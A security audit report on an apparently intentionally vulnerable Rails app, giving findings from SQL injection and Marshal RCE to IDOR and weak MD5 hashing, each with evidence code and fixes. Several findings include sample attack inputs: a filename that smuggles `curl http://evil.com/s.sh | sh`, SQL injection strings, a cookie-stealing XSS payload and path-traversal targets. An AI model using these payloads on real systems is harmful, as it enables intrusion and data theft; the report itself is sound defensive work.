
## Dockerfile

### [MEDIUM] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER`, so the Rails application (and its bundled Node.js runtime) will execute as UID 0. Any code-execution bug in the application (e.g., deserialization RCE, template injection) immediately grants the attacker root inside the container, allowing them to modify the application code, persist backdoors, tamper with any mounted volumes, and improve their odds of a container escape or access to host resources. Fix: create a non-root user (`RUN useradd app && chown -R app /myapp`) and switch with `USER app` before the entrypoint.

### [LOW] Base image referenced by mutable tag without digest pinning
- **File**: `Dockerfile:1`
- **CWE**: CWE-494
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
```
- **Explanation**: The image is pulled by a mutable registry tag with no integrity check (`@sha256:...` digest). If the registry account is compromised or the tag is re-pointed, subsequent builds silently download attacker-controlled layers — a classic software supply-chain injection vector — and `bundle install`/`gem install bundler` (both unpinned) then run inside it. Additionally, `ruby:3.4.1` is an outdated patch release of the 3.4.x line; later patch releases contain security fixes (e.g., for Net::IMAP and CGI handling), so the image ships known-vulnerable Ruby libraries. Fix: pin the image by digest (`ruby:3.4.1@sha256:<digest>`) and pin the bundler version.

### [LOW] Entire build context copied into image, risking secret leakage into layers
- **File**: `Dockerfile:9`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD . /myapp` copies the whole build context into the image, and no `.dockerignore` is present in the repo to scope it. Local-only files commonly found in Rails projects — `.env`, `config/master.key`, `.git/` history, `tmp/`, `log/` — get baked into the image layers. Anyone who can pull the image (registry, CI cache, artifact store) can extract those secrets with simple layer inspection (`docker history` / `docker save`), leading to credential compromise (e.g., Rails `master.key` decrypts `credentials.yml.enc`, yielding DB/API secrets). Fix: replace `ADD` with `COPY` of an explicit file list and add a `.dockerignore` excluding secrets, VCS, and log directories.

## app/controllers/admin_controller.rb

### [CRITICAL] Mass Assignment — unrestricted update of any user attribute (privilege escalation)
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
user.save!
```
- **Explanation**: `params[:user]` is explicitly converted with `to_unsafe_h` and passed straight into `user.update` with no strong parameters or attribute whitelist. An attacker who reaches this action can submit `user[admin]=true` to grant themselves (or the user identified by `admin_id`) administrator privileges, or overwrite another user's `email`/`password`/`password_confirmation` fields to hijack the account. Combined with the authorization bypass below, any authenticated user can take over the primary admin account (user #1) by sending `admin_id=1` plus `user[password]=...&user[password_confirmation]=...`, achieving full application compromise.

### [HIGH] Broken Access Control — admin authorization check skipped when `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3` (and `:75-77`)
- **CWE**: CWE-863
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
```
```ruby
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` before_action only runs when `params[:admin_id] != "1"`. Any authenticated non-admin user can bypass the entire admin authorization by simply appending `admin_id=1` to a request (e.g., `GET /admin/dashboard?admin_id=1`, `GET /admin/get_all_users?admin_id=1`, `GET /admin/analytics?admin_id=1&...`), gaining access to the admin dashboard, analytics data, and the full user list. For `update_user`/`delete_user`, the same parameter also selects the target record, so `admin_id=1` simultaneously bypasses the check and targets the primary admin account, which the attacker can then modify or delete.

### [HIGH] SQL Injection — attacker-controlled parameter keys interpolated into the query field list
- **File**: `app/controllers/admin_controller.rb:13-17` (and `:70-72`)
- **CWE**: CWE-89
- **Evidence**:
```ruby
if params[:field].nil?
  fields = "*"
else
  fields = custom_fields.join(",")
end

if params[:ip]
  @analytics = Analytics.hits_by_ip(params[:ip], fields)
```
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The SELECT field list is built by joining raw, attacker-controlled hash keys (`params[:field].keys` — hash keys are arbitrary attacker-supplied strings) and passed into `Analytics.hits_by_ip`, which feeds it unsanitized into the query (`.select(fields)` in the Analytics model). A request such as `GET /admin/analytics?admin_id=1&ip=127.0.0.1&field[* FROM users;--]=x` injects arbitrary SQL into the SELECT clause, allowing exfiltration of any table's data (e.g., user credentials) or database manipulation. It is reachable by any authenticated user via the `admin_id=1` authorization bypass above.

### [MEDIUM] Insecure Direct Object Reference — `get_user` exempt from admin authorization exposes any user's data
- **File**: `app/controllers/admin_controller.rb:3` (and `:27-28`)
- **CWE**: CWE-639
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
```
```ruby
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: The `get_user` action is explicitly excluded (`except: [:get_user]`) from the `administrative` authorization check, so any authenticated, non-privileged user can access it directly. By iterating over `admin_id` values (e.g., `GET /admin/get_user?admin_id=2`, `admin_id=3`, ...), an attacker can enumerate all users and retrieve their full records — including email addresses and the `admin` flag rendered by the view — information that should only be visible to administrators, facilitating further attacks such as targeted account takeover.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Unsafe reflection: attacker-controlled class constantization exposes arbitrary model data
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470
- **Evidence**:
```
  9      if params[:class]
 10        model = params[:class].classify.constantize
 11        respond_with model.find(params[:id]).to_json
...
 17        model = params[:class].classify.constantize
 18        respond_with model.all.to_json
```
- **Explanation**: The `class` request parameter is passed to `classify.constantize`, letting the attacker instantiate any class in the application namespace. By requesting e.g. `GET /api/v1/mobile/index?class=users` (or `?class=user`), an attacker gets `User.all.to_json` — a full dump of every user record with **all** columns serialized by default (emails, `password_digest`/`encrypted_password`, `reset_password_token`, API keys, etc.). The same works in `show` (`?class=users&id=1`) for single records, and for any other model (`sessions`, `tokens`, `invoices`, ...). Because `to_json` on an ActiveRecord model serializes every attribute unless explicitly restricted, this is a direct mass data-exposure primitive, and instantiating arbitrary non-model constants can trigger unintended side effects in classes whose constructors/initializers perform work.

### [HIGH] Authentication disabled for data-returning endpoints
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```
  3    skip_before_action :authenticated
```
- **Explanation**: The global `authenticated` before_action is explicitly skipped for every action in this controller, so `show` and `index` are reachable by completely anonymous users. Combined with the unsafe `constantize` above, any unauthenticated attacker can enumerate and dump arbitrary database tables (all users, sessions, tokens) without any credential. Even if the reflection issue were fixed, any future action added to this controller would silently inherit the missing authentication — a broken access control design.

### [MEDIUM] Access gate based on spoofable User-Agent header
- **File**: `app/controllers/api/v1/mobile_controller.rb:30`
- **CWE**: CWE-807
- **Evidence**:
```
 26    def mobile_request?
 27      if session[:mobile_param]
 28        session[:mobile_param] == "1"
 29      else
 30        request.user_agent =~ /ios|android/i
 31      end
 32    end
```
- **Explanation**: The only access control besides the (skipped) authentication is a check that the request comes from a "mobile" client, decided solely by the `User-Agent` header — a value fully controlled by the attacker. Sending `User-Agent: android` trivially passes the gate. Moreover, as a `before_action` it merely returns a boolean instead of rendering/redirecting, so in current Rails versions it does not reliably halt non-mobile requests at all. Security decisions must never rely on untrusted client-supplied headers.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection globally disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
#protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out and never re-enabled anywhere in this base controller, so no CSRF token verification is performed for this controller or any controller inheriting from it. An attacker can host a page that silently submits a form or fires a cross-origin request to any state-changing endpoint (profile updates, fund transfers, admin actions) while the victim is authenticated via the `auth_token` cookie or session cookie. The request will be processed with the victim's privileges, since the server accepts it without a valid authenticity token.

### [MEDIUM] No-op sanitizer permits CSS/HTML injection
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
def sanitize_font(css)
  css
end
```
- **Explanation**: `sanitize_font` is exposed as a view helper (`helper_method :sanitize_font`), signaling that views rely on it to neutralize user-supplied font/CSS values before rendering, but it returns its input completely unmodified. Any user-controlled styling passed through this helper is emitted verbatim into the page, allowing attackers to inject arbitrary CSS (defacement, UI redressing, data exfiltration via `url()`/`background` payloads) and, depending on the surrounding output context, achieve stored cross-site scripting.

### [LOW] Attacker-controlled Host header injected into mailer URL options
- **File**: `app/controllers/application_controller.rb:14-15`
- **CWE**: CWE-640
- **Evidence**:
```
ActionMailer::Base.default_url_options[:protocol] = request.protocol
ActionMailer::Base.default_url_options[:host]     = request.host_with_port
```
- **Explanation**: `request.host_with_port` is derived from the client-supplied `Host` header and is written into the global mailer URL options on every request. Any email generated during such a request (password resets, notifications) will build its links using the attacker-controlled host. An attacker who can trigger an email containing a tokenized link (e.g., a password reset for the victim's account) can point that link at a domain they control and harvest the token — a classic host-header/password-reset poisoning attack.

## app/controllers/benefit_forms_controller.rb

### [HIGH] Arbitrary file read via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is fully attacker-controlled and passed directly as the file path. An authenticated user can request `?type=File&name=/etc/passwd` or `?type=File&name=config/credentials.yml.enc` (or use `../../` sequences). With `type=File`, `File.new(path)` opens any file readable by the application process and `send_file` streams its contents back as an attachment. This allows reading application secrets (e.g., `config/database.yml`, Rails credentials, `.env`), other users' uploaded benefit documents, and system files — regardless of who owns the file. There is no path canonicalization, allowlist, or ownership check.

### [HIGH] Unsafe reflection: user-controlled `constantize` allows arbitrary class instantiation
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is used to look up and instantiate any constant in the application (or any loaded gem/Rails class) with an attacker-supplied constructor argument. This is unsafe reflection: e.g., `type=File` turns the endpoint into a generic file-open primitive, and any other class whose `new(String)` has side effects (sockets, resources, adapters) can be constructed by an attacker. It also bypasses the intended `Benefits`-only design and, combined with the unvalidated `path`, directly enables the arbitrary file read above. The class name must be restricted to a fixed allowlist (e.g., `["Benefits"]`) or removed entirely.

### [MEDIUM] User-uploaded files stored under `public/` and served without authentication
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: Uploaded benefit forms (PDFs/DOCs/images likely containing personal and medical/financial data) are stored in `Rails.root/public/data`, a directory that is served statically by the web server/application without passing through any controller authentication or authorization logic. Anyone who knows or guesses a stored filename (original filenames are preserved, as shown by `file.original_filename` being used for upload feedback) can fetch the document directly via `/data/<filename>` without an account, completely bypassing the `current_user`-scoped access the controller attempts to enforce. Files with sensitive data must be stored outside the web root and delivered through an authorized, send_file-style endpoint.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization of user-controlled input via `Marshal.load` leading to Remote Code Execution
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: `params[:user]` is fully attacker-controlled and is Base64-decoded then passed directly to `Marshal.load`. Ruby's `Marshal` format supports arbitrary object instantiation, and deserializing untrusted data allows an attacker to craft a malicious object graph (well-known gadget chains against Rails/ActiveRecord, e.g. payloads built with tools like `universal_rce_payload`) that executes arbitrary OS commands or Ruby code the moment `Marshal.load` is called. Any unauthenticated attacker (the action skips `:authenticated`) can POST `user=<base64 marshal payload>` to `reset_password` and achieve full remote code execution on the server, resulting in complete application and data compromise.

### [HIGH] Predictable, non-expiring password reset tokens (unsalted MD5 of the email address)
- **File**: `app/controllers/password_resets_controller.rb:47-49`
- **CWE**: CWE-640
- **Evidence**:
```
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is simply the sequential user ID concatenated with the unsalted MD5 hash of the user's email address — both values are either guessable or publicly known. An attacker who knows a victim's email can compute the token offline (`echo -n victim@corp.com | md5sum` → token `1-<hash>`), pass the `is_valid?` check on line 53-60, and reach the password reset form without ever needing access to the victim's inbox. There is no secret, no expiry, no single-use enforcement, and no rate limiting, so tokens can be forged at will and reused forever. This is a complete password-reset bypass enabling account takeover of any user (including administrative accounts) whose email address is known.

### [HIGH] Reflected XSS via `.html_safe` on attacker-controlled `params[:email]`
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The raw, unescaped value of `params[:email]` is interpolated into the flash message and then explicitly marked as trusted HTML with `.html_safe`, which suppresses Rails' output escaping when the flash is rendered. An attacker can craft a link such as `?email=<img src=x onerror=alert(document.cookie)>` that victims click; the injected JavaScript executes in the context of the application origin, enabling session cookie theft, credential harvesting via a fake reset form, or defacement of the password reset page.

### [MEDIUM] Password reset performed without any token verification or authorization (missing authorization)
- **File**: `app/controllers/password_resets_controller.rb:5-10`
- **CWE**: CWE-862
- **Evidence**:
```
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

  if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
    user.password = params[:password]
    user.save!
```
- **Explanation**: The token validated in `confirm_token` is never re-checked here: the endpoint authorizes a password change based solely on a client-supplied serialized `user` object. An attacker who supplies a Marshal blob of a `User` record (e.g., the one embedded in the reset form, obtainable via the forgeable token above, or a self-dumped blob with the `id` attribute altered to the victim's ID) can set an arbitrary new password for any user. Combined with the predictable token generation, this yields a trivially exploitable unauthenticated account takeover path for arbitrary accounts.

### [LOW] User enumeration via differential flash messages in forgot-password flow
- **File**: `app/controllers/password_resets_controller.rb:32-36`
- **CWE**: CWE-204
- **Evidence**:
```
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
end
```
- **Explanation**: The response differs depending on whether the submitted email address exists in the database ("email sent" vs. "issue sending"), allowing an unauthenticated attacker to enumerate valid user/email accounts. This is especially damaging here because the reset token is derived from the email address (see the MD5 token finding), so harvested emails can be directly converted into valid password reset tokens.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference – unauthorized deletion of other users' payment records
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
    def destroy
      pay = Pay.find_by_id(params[:id])
      if pay.present? and pay.destroy
```
- **Explanation**: The `destroy` action looks up the `Pay` record solely by the attacker-controlled `params[:id]` and never verifies that the record belongs to `current_user` (unlike `update_dd_info`, which scopes data via `current_user.id`). Any authenticated user can delete another user's direct-deposit/bank record simply by iterating over IDs (e.g., `DELETE /pay/123`). This is a broken-access-control/IDOR flaw allowing unauthorized modification (deletion) of other users' financial data, which can be used to disrupt victims' payroll deposits.

### [HIGH] Missing authorization on decryption endpoint creates a decryption oracle for sensitive bank data
- **File**: `app/controllers/pay_controller.rb:38-41`
- **CWE**: CWE-862
- **Evidence**:
```
    def decrypted_bank_acct_num
      decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
      respond_to do |format|
        format.json { render json: {account_num: decrypted || "No Data" } }
      end
    end
```
- **Explanation**: This endpoint decrypts an arbitrary attacker-supplied ciphertext (`params[:value_to_decrypt]`) and returns the plaintext bank account number, with no check that the value belongs to `current_user` and no authorization beyond (presumably) authentication. Because `Encryption.decrypt_sensitive_value` necessarily uses a system-wide key, any authenticated user can submit ciphertexts obtained elsewhere (database leaks, logs, backups, other users' records, other endpoints) and have the application decrypt them — turning the endpoint into a decryption oracle for all encrypted bank account numbers in the system. The plaintext full bank account number is also returned directly in the JSON response, exposing highly sensitive PCI/financial data without need-to-know controls.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via user-controlled `url` parameter after login
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` request parameter is passed unvalidated straight into `redirect_to` (line 26) after successful authentication. An attacker crafts a link such as `https://app.example.com/sessions/new?url=https://evil.example.com/phish` (or a protocol-relative `//evil.example.com`). When a victim logs in through this link, they are redirected to the attacker-controlled site, which can be styled to look like the application ("session expired, please re-enter your password") to harvest credentials, or to a drive-by download page. Because the redirect only happens after a successful login, the phishing page gains credibility (victim believes they just authenticated), and the attacker can also capture the fact that the victim uses the target app. The destination host is never checked against the application's own host.

### [LOW] Remember-me token is never invalidated or rotated server-side on logout
- **File**: `app/controllers/sessions_controller.rb:34`
- **CWE**: CWE-613
- **Evidence**:
```
cookies.permanent[:auth_token] = user.auth_token
...
def destroy
  cookies.delete(:auth_token)
  reset_session
  redirect_to root_path
end
```
- **Explanation**: When "remember me" is used, the raw `auth_token` is stored via the plain cookie jar (not `cookies.encrypted`/`cookies.signed`, so the cookie value is the database token itself) with a `permanent` (~20-year) expiry. On logout, the controller only deletes the cookie from the browser — the token in the database is neither rotated nor invalidated. Consequently, any copy of that token (obtained via XSS if HttpOnly is not enforced, network interception, server/proxy logs, browser sync, or a shared machine) remains a valid, non-expiring bearer credential: an attacker can replay it to fully authenticate at any time, even after the victim logs out or changes their password. Logout therefore does not actually terminate remember-me sessions.

## app/controllers/tutorials_controller.rb

### [MEDIUM] ReDoS via nested quantifiers in username validation
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```
    # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
    # This is the canonical ReDoS example
    username_pattern = /^(a+)+$/

    begin
      start_time = Time.now
      is_valid = username =~ username_pattern
```
- **Explanation**: `params[:username]` (fully attacker-controlled) is matched against `^(a+)+$`, the canonical catastrophic-backtracking pattern. Input such as `"a"*30 + "!"` forces exponential backtracking in Ruby's Onigmo engine. Although Rails 8's default `Regexp.timeout = 1` raises `Regexp::TimeoutError` (rescued here) and prevents an infinite hang, every malicious request still burns up to a full second of CPU — a ~10,000x+ amplification over a normal request. Because the endpoint is unauthenticated (see the `skip_before_action :authenticated` finding below), an attacker can trivially script concurrent requests to saturate all worker threads/processes and deny service to legitimate users.

### [MEDIUM] ReDoS via nested quantifiers in email validation
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```
    email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/

    begin
      start_time = Time.now
      is_valid = email =~ email_pattern
```
- **Explanation**: The domain portion `(([a-zA-Z0-9\-]+\.)+)` followed by the alternation `([a-zA-Z]{2,4}|[0-9]{1,3})` creates ambiguous repetition: an input such as `a@a.a.a.a....a.!` (many `a.` repetitions terminated by a non-matching character) makes the engine try every possible split of the domain labels, causing exponential backtracking. As with the username endpoint, the 1-second `Regexp.timeout` caps each match but does not prevent resource exhaustion: unauthenticated attackers can send a stream of crafted `email` parameters to consume ~1 CPU-second per request, amplifying a cheap HTTP request into heavy CPU load and degrading/DoSing the application.

### [MEDIUM] Authentication disabled for entire controller (broken access control)
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-306
- **Evidence**:
```
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: `skip_before_action :authenticated` removes the application-wide authentication gate for every action in this controller (`credentials`, `redos_email`, `redos_username`, `supply_chain`, `check_dependencies`), so any anonymous user can invoke them. This is the enabling weakness for the ReDoS findings above: it converts the CPU-intensive regex endpoints into an unauthenticated denial-of-service vector, since no credentials or rate-limiting gate are required to reach them. It also exposes the controller's endpoints/data to unauthenticated users, violating the access-control model enforced elsewhere in the application via the `authenticated` filter.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The client-supplied `params[:user][:id]` is concatenated directly into the SQL WHERE clause instead of using a placeholder (`User.where(id: params[:user][:id])`). Any authenticated attacker can submit e.g. `user[id]=1' OR '1'='1' --` or a `UNION SELECT` payload to make the query return arbitrary rows/columns from the database (password hashes, reset tokens, other users' data), or to select a different user's record so the subsequent `update` modifies it. Depending on DB privileges, the injection can also be escalated to write or execute statements, resulting in full compromise of the application's data.

### [CRITICAL] Insecure direct object reference: arbitrary user update and account takeover
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The record to modify is chosen solely by the client-controlled `params[:user][:id]`; the action never verifies that the fetched user is `current_user`. Any authenticated user can therefore update any other user's email, first/last name, and — because the new password is accepted when it merely matches its confirmation, with no check of the current password — change the victim's password and take over the account. This yields full account takeover of arbitrary users, including administrator accounts.

### [HIGH] Mass assignment: `admin` attribute permitted on update (privilege escalation)
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The `:admin` attribute is explicitly whitelisted and passed to `user.update` (line 32). Any authenticated user can send `user[admin]=true` in an update request and flip their own account (or, combined with the IDOR above, any account) to administrator, gaining complete privileged access to the application.

### [HIGH] Mass assignment via `permit!` on registration
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every parameter, and the result is passed straight to `User.new` in `create` (line 11). An unauthenticated attacker can register an account while posting `user[admin]=true` (and any other model attribute, e.g. password-digest or role fields), and be created directly as an administrator. This is a pre-authentication privilege escalation path.

## app/controllers/work_info_controller.rb

### [HIGH] Broken access control (IDOR) – any user can view other users' work information
- **File**: `app/controllers/work_info_controller.rb:4-8`
- **CWE**: CWE-639
- **Evidence**:
```
    @user = User.find_by(id: params[:user_id])
    if !(@user) || @user.admin
      flash[:error] = "Sorry, no user with that user id exists"
      redirect_to home_dashboard_index_path
    end
```
- **Explanation**: The record to display is selected entirely from the attacker-controlled `params[:user_id]`, and the only authorization check is whether the target user exists and is not an admin. There is no verification that the requested `user_id` belongs to the currently authenticated user (e.g., comparing against `current_user.id`) or that the current user has any entitlement to that record. Any authenticated user can therefore iterate over `user_id` values (`/work_info?user_id=1`, `user_id=2`, ...) and have the `index` view render the work information (salary, PII, etc.) of every other non-admin user. This is a classic Insecure Direct Object Reference / BOLA; the impact is unauthorized disclosure of sensitive personal and employment data for all non-admin accounts.

## app/models/benefits.rb

### [CRITICAL] OS command injection via `system()` with user-controlled filename
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is fully attacker-controlled (the `filename` in a multipart upload is set by the client). The command string is passed to `system()` in single-string form, so it is executed by `/bin/sh` and shell metacharacters are interpreted. An attacker uploads a file named e.g. `x; curl http://evil.com/s.sh | sh #` and triggers the code path with `backup == "true"` (line 10). `File.open` on line 7 happily creates a file with that literal name on Linux, then the shell splits the command at `;` and executes the injected payload with the privileges of the Rails process — full remote command execution on the server.

### [CRITICAL] Path traversal — arbitrary file write from `original_filename`
- **File**: `app/models/benefits.rb:6`
- **CWE**: CWE-22
- **Evidence**:
```
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: The uploaded file's name is concatenated directly into the destination path with no sanitization, basename extraction, or whitelist check. A crafted multipart request with `filename="../../config/initializers/evil.rb"`, `../../../etc/cron.d/pwn`, or `../../.ssh/authorized_keys` writes attacker-controlled content to any location writable by the application user. Overwriting an initializer, crontab entry, or SSH key typically escalates this arbitrary write into full remote code execution; overwriting existing application/config files causes corruption or backdoor persistence.

### [MEDIUM] Unrestricted file upload into web-served `public/` directory (stored XSS)
- **File**: `app/models/benefits.rb:5`
- **CWE**: CWE-434
- **Evidence**:
```
data_path = Rails.root.join("public", "data")
```
- **Explanation**: Uploaded files are stored under `public/`, which is served verbatim by the web server, with no validation of extension, content type, content, or size, and the attacker also controls the stored filename. An attacker can upload a file named `evil.html` (or `.svg`) containing JavaScript and get it served at `/data/evil.html` from the application's own origin, yielding stored XSS against any user who visits the URL, as well as free hosting of phishing/malware content on a trusted domain.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55`
- **CWE**: CWE-916
- **Evidence**:
```
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
```
if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: Passwords are stored as unsalted MD5 digests (`Digest::MD5.hexdigest`) both on save and during authentication. MD5 is cryptographically broken for password storage: it is extremely fast on GPUs (billions of guesses/sec) and, being unsalted, identical passwords produce identical hashes, making precomputed rainbow-table attacks trivial. An attacker who obtains a copy of the database (via SQL injection, backup leak, etc.) can offline-crack the majority of user passwords, leading to mass account takeover. The comparison at line 45 additionally uses a non-constant-time `==`, leaking timing information on the digest bytes.

### [MEDIUM] Authentication token derived deterministically from sequential user ID (no randomness)
- **File**: `app/models/user.rb:61`
- **CWE**: CWE-330
- **Evidence**:
```
self[column] = Encryption.encrypt_sensitive_value(self.id)
```
- **Explanation**: The `auth_token` — a credential used to identify the user — is generated solely by encrypting the sequential, enumerable user `id`. It contains no per-user entropy (`SecureRandom` is never used), so the token is a fixed, predictable function of the user ID. If the `Encryption` helper uses a static key/IV (typical for such wrappers, and required here for the uniqueness loop to be meaningful), an attacker who signs up and observes the token for their own ID can derive the mapping and predict/forge other users' tokens, enabling session/remember-me hijacking and account takeover wherever `auth_token` is accepted.

### [LOW] Username enumeration via differential authentication error messages
- **File**: `app/models/user.rb:44`
- **CWE**: CWE-204
- **Evidence**:
```
raise "#{email} doesn't exist!" if !(user)
if user.password == Digest::MD5.hexdigest(password)
  auth = user
else
  raise "Incorrect Password!"
```
- **Explanation**: `User.authenticate` raises distinct, attacker-readable messages depending on whether the email exists ("...doesn't exist!") versus whether the password is wrong ("Incorrect Password!"). An attacker can script requests against the login endpoint and enumerate valid registered email addresses from the differing responses, then focus credential-stuffing or password-guessing attacks only on confirmed accounts. The interpolated `email` is also echoed back verbatim in the exception message.

### [LOW] Weak password policy (6-character minimum, no complexity)
- **File**: `app/models/user.rb:7`
- **CWE**: CWE-521
- **Evidence**:
```
validates :password, presence: true,
                     confirmation: true,
                     length: {within: 6..40},
                     on: :create,
                     if: :password
```
- **Explanation**: The only password strength control is a minimum length of 6 characters with no complexity or breached-password checks. Combined with the unsalted MD5 storage above, this drastically lowers the cost of offline cracking: short passwords fall to dictionary/brute-force attacks in seconds, so an attacker with the password hashes can compromise a large fraction of accounts. Additionally, the validations are applied only `on: :create`, so password changes via update bypass even these weak rules.

## app/models/work_info.rb

### [HIGH] Cleartext storage of sensitive data (SSN) — encryption callback disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```
  5  #before_save :encrypt_ssn
```
- **Explanation**: The only hook that would encrypt the SSN before persistence is commented out, and nothing else ever calls `encrypt_ssn`. As a result, the full plaintext `SSN` attribute is written directly to the database (and can also leak into logs, backups, and debug dumps). Any attacker who gains database access — via SQL injection elsewhere, a leaked backup, or a compromised DB host — obtains every employee's complete Social Security Number, enabling identity theft at scale. The `decrypt_ssn`/`last_four` methods confirm the design intent was encrypted storage, which is silently not enforced.

### [HIGH] Hardcoded, globally shared encryption key (CWE-321)
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```
  29    def key
  30      raise "Key Missing" unless KEY.present?
  31      KEY
  32    end
  ...
  15      aes.key = key[0..31]
```
- **Explanation**: The key protecting all SSNs is a single global constant (`KEY`) baked into the source tree, truncated to 32 bytes and reused for every record. Anyone with read access to the codebase (repository leak, exposed source via misconfigured deployment, insider, supply-chain compromise) recovers the key and can decrypt every employee's SSN offline. There is no per-record key derivation, no key rotation, and no KMS/HSM backing — one hardcoded secret compromises the entire dataset.

### [MEDIUM] Unauthenticated AES-CBC (malleable ciphertext / padding-oracle exposure)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327
- **Evidence**:
```
  21    def decrypt_ssn
  22      aes = OpenSSL::Cipher.new(cipher_type)
  23      aes.decrypt
  24      aes.key = key[0..31]
  25      aes.iv = iv if iv != nil
  26      aes.update(self.encrypted_ssn) + aes.final
  27    end
```
